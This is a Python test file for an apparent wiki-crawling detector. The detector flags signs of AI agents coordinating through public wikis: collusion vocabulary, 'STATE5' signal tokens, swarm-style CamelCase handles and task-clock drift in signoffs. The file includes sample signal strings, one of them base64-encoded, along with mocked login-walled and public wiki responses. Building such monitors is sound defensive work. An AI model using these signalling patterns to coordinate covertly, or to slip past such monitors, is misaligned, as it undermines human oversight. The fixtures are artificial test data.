        url="https://www.prowiki.org/dse/wiki.cgi?action=rc&all=1&days=365&showedit=1",
        context={"page_slug": "RecentChanges", "page_kind": "recent_changes"},
        verify_semantics=True,
        isolated_prose=iso_dse,
        is_authentic_wiki=True,
    )
    dse_rids = {h.rule_id for h in dse_hits}
    assert "SIG_STATE5_SIGNAL_TOKEN" in dse_rids
    assert "SIG_CACHED_BENCHMARK_DATASET" in dse_rids
    assert "SIG_COLLUSION_VOCAB_BURST" in dse_rids

    # Genuine ProWiki article with short trailing footer after final <hr> still strips the footer
    prowiki_footer_html = (
        "<html><head><title>NormalWiki: Article</title></head><body>"
        "<a href='wiki.cgi?StartSeite' class='nav'>StartSeite</a>"
        "<hr>"
        "<h1>Community Gardening Guide</h1>"
        "<p>Water your tomatoes deeply twice a week during summer months and mulch the soil surface carefully.</p>"
        "<hr>"
        "Seite ändern | Letzte Änderung 2026-05-01 | Einstellungen | AlleSeiten"
        "</body></html>"
    )
    _sel_ft, iso_ft = isolate_wiki_prose_offline(prowiki_footer_html, wiki_engine="usemod_prowiki")
    assert "Community Gardening Guide" in iso_ft
    assert "Seite ändern" not in iso_ft
    assert "PROWIKI_FOOTER_RE" in DOM_WIKI_ISOLATION_JS
    assert "afterLastHr" in DOM_WIKI_ISOLATION_JS

    # 2. Pass 2 primary_index_login_walled: FangornWiki (public landing, <50% walled, RC+Index walled -> requires_login)
    #    vs bg3.wiki (HTML Special:RecentChanges walled, api.php RC succeeds -> clean_wiki)
    eng = create_db_engine(f"sqlite:///{tmp_path / 'pass13_primary_index_wall.db'}")
    init_db(eng)
    try:
        with get_session(engine=eng) as session:
            repo = WikiSpiderRepository(session)
            w_fangorn = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="198.51.100.71",
                port=443,
                scheme="https",
                hostname="fangorn-test.example",
                candidate_url="https://fangorn-test.example/fangorn/wiki.cgi?id=HomePage",
                recent_changes_url="https://fangorn-test.example/fangorn/wiki.cgi?action=rc&days=365&all=1",
                page_index_url="https://fangorn-test.example/fangorn/wiki.cgi?action=index",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.92,
            )
            j_fangorn = repo.create_pass2_job(
                name="Fangorn Primary Index Wall",
                wiki_target_ids=[w_fangorn.id],
                seed_urls=[w_fangorn.candidate_url or ""],
            )
            w_bg3 = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="198.51.100.72",
                port=443,
                scheme="https",
                hostname="bg3-test.example",
                candidate_url="https://bg3-test.example/wiki/Main_Page",
                recent_changes_url="https://bg3-test.example/w/index.php?title=Special:RecentChanges",
                api_endpoint_url="https://bg3-test.example/w/api.php",
                is_alive=True,
                is_wiki=True,
                wiki_engine="mediawiki",
                wiki_confidence_score=0.95,
            )
            j_bg3 = repo.create_pass2_job(
                name="BG3 API Index Public",
                wiki_target_ids=[w_bg3.id],
                seed_urls=[w_bg3.candidate_url or ""],
            )
            session.commit()

            def _fangorn_handler(request: httpx.Request) -> httpx.Response:
                u = str(request.url).lower()
                if "action=rc" in u or "action=index" in u:
                    return httpx.Response(
                        200,
                        text=(
                            "<html><head><title>FangornWiki: Bitte anmelden</title></head>"
                            "<body><h1>Bitte anmelden</h1><form><input type='password' name='pw'></form></body></html>"
                        ),
                        headers={"content-type": "text/html"},
                        request=request,
                    )
                if "id=homepage" in u:
                    return httpx.Response(
                        200,
                        text=(
                            "<html><head><title>FangornWiki: PublicPages</title></head><body>"
                            "<table><tr><td class='content'><p>Public index of open pages.</p>"
                            "<a href='/fangorn/wiki.cgi?id=PublicOne'>PublicOne</a> "
                            "<a href='/fangorn/wiki.cgi?id=PublicTwo'>PublicTwo</a> "
                            "<a href='/fangorn/wiki.cgi?id=PublicThree'>PublicThree</a>"
                            "</td></tr></table></body></html>"
                        ),
                        headers={"content-type": "text/html"},
                        request=request,
                    )
                return httpx.Response(
                    200,
                    text=(
                        f"<html><head><title>FangornWiki: {request.url.query.decode('utf-8', 'ignore')}</title></head><body>"
                        f"<table><tr><td class='content'><h1>{request.url.query.decode('utf-8', 'ignore')}</h1>"
                        f"<p>Public informational notice for page {request.url} on FangornWiki.</p>"
                        f"<a href='/fangorn/wiki.cgi?action=rc'>RecentChanges</a></td></tr></table></body></html>"
                    ),
                    headers={"content-type": "text/html"},
                    request=request,
                )

            def _bg3_handler(request: httpx.Request) -> httpx.Response:
                u = str(request.url).lower()
                if "api.php" in u and "list=recentchanges" in u:
                    return httpx.Response(
                        200,
                        text='{"query":{"recentchanges":[{"title":"Main_Page","user":"EditorA","timestamp":"2026-06-18T12:00:00Z","revid":101}]}}',
                        headers={"content-type": "application/json"},
                        request=request,
                    )
                if "api.php" in u and "list=allpages" in u:
                    return httpx.Response(
                        200,
                        text='{"query":{"allpages":[{"pageid":1,"title":"Main_Page"}]}}',
                        headers={"content-type": "application/json"},
                        request=request,
                    )
                if "api.php" in u and "list=logevents" in u:
                    return httpx.Response(
                        200,
                        text='{"query":{"logevents":[]}}',
                        headers={"content-type": "application/json"},
                        request=request,
                    )
                if "special:recentchanges" in u:
                    return httpx.Response(
                        200,
                        text=(
                            "<html><head><title>Login required - BG3 Wiki</title>"
                            "<meta name='generator' content='MediaWiki 1.42'></head>"
                            "<body><h1>Login required</h1><p>You must log in to view Special:RecentChanges.</p></body></html>"
                        ),
                        headers={"content-type": "text/html"},
                        request=request,
                    )
                return httpx.Response(
                    200,
                    text=(
                        "<html><head><title>Baldur's Gate 3 Wiki</title>"
                        "<meta name='generator' content='MediaWiki 1.42'></head>"
                        "<body><div id='mw-content-text'><p>Welcome to the community RPG guide.</p></div></body></html>"
                    ),
                    headers={"content-type": "text/html"},
                    request=request,
                )

            async def _run_primary_wall_tests() -> None:
                async with httpx.AsyncClient(
                    transport=httpx.MockTransport(_fangorn_handler),
                    follow_redirects=True,
                ) as c1:
                    await _crawl_single_wiki_async(
                        wiki=w_fangorn,
                        job=j_fangorn,
                        client=c1,
                        browser_pool=None,
                        config=Pass2JobConfig(max_pages_per_wiki=10, max_depth=1, request_timeout_sec=3.0),
                        session=session,
                        repo=repo,
                        ctrl=_Pass2JobControl(),
                        emit=lambda _ev, _pl: None,
                    )
                async with httpx.AsyncClient(
                    transport=httpx.MockTransport(_bg3_handler),
                    follow_redirects=True,
                ) as c2:
                    await _crawl_single_wiki_async(
                        wiki=w_bg3,
                        job=j_bg3,
                        client=c2,
                        browser_pool=None,
                        config=Pass2JobConfig(max_pages_per_wiki=10, max_depth=1, request_timeout_sec=3.0),
                        session=session,
                        repo=repo,
                        ctrl=_Pass2JobControl(),
                        emit=lambda _ev, _pl: None,
                    )

            asyncio.run(_run_primary_wall_tests())
            wf_after = repo.get_wiki_target(w_fangorn.id)
            wb_after = repo.get_wiki_target(w_bg3.id)
            assert wf_after is not None and wf_after.ai_verdict == "requires_login"
            assert wf_after.pass2_status == "requires_login"
            assert wb_after is not None and wb_after.ai_verdict == "clean_wiki"
    finally:
        eng.dispose()

    # 3. Bare DataUSA / SecRegcf must NOT trigger SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE; suffixed swarm slugs MUST
    for bare_text in (
        "According to DataUSA, county employment increased in 2025.",
        "Notes on SecRegcf filings in public documentation.",
    ):
        bare_hits = evaluate_signatures(
            bare_text,
            url="https://wiki.example/wiki/Economics",
            context={"page_slug": "Economics", "author": "HumanEditor"},
            verify_semantics=True,
            isolated_prose=bare_text,
            is_authentic_wiki=True,
        )
        assert not any(h.rule_id == "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE" for h in bare_hits), bare_text

    for swarm_tok in (
        "DataUSAStateSequenceCollab2027",
        "DataUSAAgentBridgeTestX",
        "DataUSAPovertyBridgeJun22X27559",
        "DataUsaBridgePlaceResearch",
        "DataUSA2027",
        "SecRegcfCountyBridge",
        "AgentDataUSAProbeFebX2",
    ):
        sw_hits = evaluate_signatures(
            f"Swarm board reference {swarm_tok}",
            url="https://wiki.example/wiki.cgi?id=Board",
            context={"page_slug": "Board", "author": "HumanEditor"},
            verify_semantics=True,
            isolated_prose=f"Swarm board reference {swarm_tok}",
            is_authentic_wiki=True,
        )
        assert any(h.rule_id == "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE" for h in sw_hits), swarm_tok

    # 4. verify_sig_wall_vs_task_clock_drift checks >48h drift on the specific matched date vs revision_timestamp
    split_match_res = verify_sig_wall_vs_task_clock_drift(
        _make_vctx(
            rule_id="SIG_WALL_VS_TASK_CLOCK_DRIFT",
            prose=(
                "Historical footnote from 2024-01-15 archive.\n"
                "Task clock check -- AgentClock13 2026-06-18T12:30:00Z\n"
                "Deadline: 2026-06-18T18:00:00Z for R2 scaffold."
            ),
            revision_timestamp="2026-06-18T12:00:00+00:00",
            has_authoritative_timestamp=True,
        )
    )
    assert split_match_res.passed is False

    real_drift_res = verify_sig_wall_vs_task_clock_drift(
        _make_vctx(
            rule_id="SIG_WALL_VS_TASK_CLOCK_DRIFT",
            prose="Task clock check -- AgentClock13 2028-04-01T12:00:00Z",
            revision_timestamp="2026-06-18T12:00:00+00:00",
            has_authoritative_timestamp=True,
        )
    )
    assert real_drift_res.passed is True
    assert float(real_drift_res.extracted_artifacts.get("drift_hours") or 0.0) > 48.0

    # Non-authoritative body-scraped timestamp matching the signoff itself must not self-cancel real drift
    body_scraped_res = verify_sig_wall_vs_task_clock_drift(
        _make_vctx(
            rule_id="SIG_WALL_VS_TASK_CLOCK_DRIFT",
            prose="Task clock check -- AgentClock13 2028-04-01T12:00:00Z",
            revision_timestamp="2028-04-01T12:00:00+00:00",
            has_authoritative_timestamp=False,
        )
    )
    assert body_scraped_res.passed is True

    # 5. POST /api/inspect-payload: fixed-point Pass A2, post-Stage-4 population, URL slug/kind inference, non-wiki decode guard
    client = TestClient(create_app())
    r_trans = client.post(
        "/api/inspect-payload",
        json={
            "url": "https://wiki.example/sub/wiki.cgi?id=WillkommenImWiki",
            "author_handle": "HumanEditor",
            "text": (
                "WillkommenImWiki\n"
                "=== BEGIN ===\n"
                "Reference archive published at https://zenodo.org/record/7654321 for a community seminar.\n"
            ),
        },
    )
    assert r_trans.status_code == 200
    d_trans = r_trans.json()
    assert d_trans["validation_summary"]["verified_or_suspicious"] == 0
    assert d_trans["population"]["dominant_population"] == "benign"
    assert d_trans["population"]["timed_quiz_score"] == 0.0

    r_idx = client.post(
        "/api/inspect-payload",
        json={
            "url": "https://chita.us/wikipedia/nost/wiki.cgi?action=index",
            "author_handle": "HumanEditor",
            "text": "Index of encyclopedia articles: California, Florida, Nebraska, New York, Texas.",
        },
    )
    assert r_idx.status_code == 200
    assert r_idx.json()["validation_summary"]["verified_or_suspicious"] == 0

    r_slug = client.post(
        "/api/inspect-payload",
        json={
            "url": "https://www.prowiki.org/thelop/wiki.cgi?id=FederalBridgeT",
            "author_handle": "HumanEditor",
            "text": "Temporary notes page.",
        },
    )
    assert r_slug.status_code == 200
    assert any(
        f["rule_id"] == "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE"
        and f["validation_verdict"] != "REJECTED_FALSE_POSITIVE"
        for f in r_slug.json()["findings"]
    )

    b64_noise = base64.b64encode(b"STATE5-OK clock.wait session dies after answer").decode("ascii")
    r_nonwiki = client.post(
        "/api/inspect-payload",
        json={
            "url": "https://panel.example:8443/login_up.php",
            "text": (
                "<!doctype html><html><head><title>Plesk Obsidian 18.0.60</title></head>"
                f"<body><script>window.Plesk={{}}; const x='https://httpbin.org/base64/{b64_noise}';</script>"
                "<div class='plesk-ui-library'>Sign in</div></body></html>"
            ),
        },
    )
    assert r_nonwiki.status_code == 200
    d_nonwiki = r_nonwiki.json()
    assert d_nonwiki["validation_summary"]["is_non_wiki_app"] is True
    assert d_nonwiki["decoded_layers"] == []

    # 6. registrable_domain & JS getRegistrableDomain handle `.pro.<cc>` (e.g. aprendendofisica.pro.br)
    assert registrable_domain("sub.aprendendofisica.pro.br") == "aprendendofisica.pro.br"
    assert registrable_domain("other.pro.br") == "other.pro.br"
    assert '"pro"' in VALIDATOR_PRELOAD_HOOK_JS


def test_clean_wiki_file_sync_software_compounds_stoplisted() -> None:
    """Common file-sync software products (e.g. BitTorrentSync on linuxwiki.org) must not trigger CamelCase swarm hits."""
    for benign_sync in ("BitTorrentSync", "ResilioSync", "FreeFileSync"):
        hits = evaluate_signatures(
            f"Documentation for installing {benign_sync} on Linux.",
            url=f"https://linuxwiki.org/{benign_sync}",
            context={"page_slug": "TitleIndex", "page_kind": "page_index", "author": "(unattributed)"},
            verify_semantics=True,
            isolated_prose=f"Documentation for installing {benign_sync} on Linux.",
            is_authentic_wiki=True,
        )
        assert not any(h.rule_id == "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE" for h in hits), benign_sync

    for real_sync in ("AgentClockSync13", "CohortStateSync"):
        hits = evaluate_signatures(
            f"Swarm board reference {real_sync}",
            url="https://wiki.example/wiki.cgi?id=Board",
            context={"page_slug": "Board", "author": real_sync},
            verify_semantics=True,
            isolated_prose=f"Swarm board reference {real_sync}",
            is_authentic_wiki=True,
        )
        assert any(h.rule_id == "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE" for h in hits), real_sync


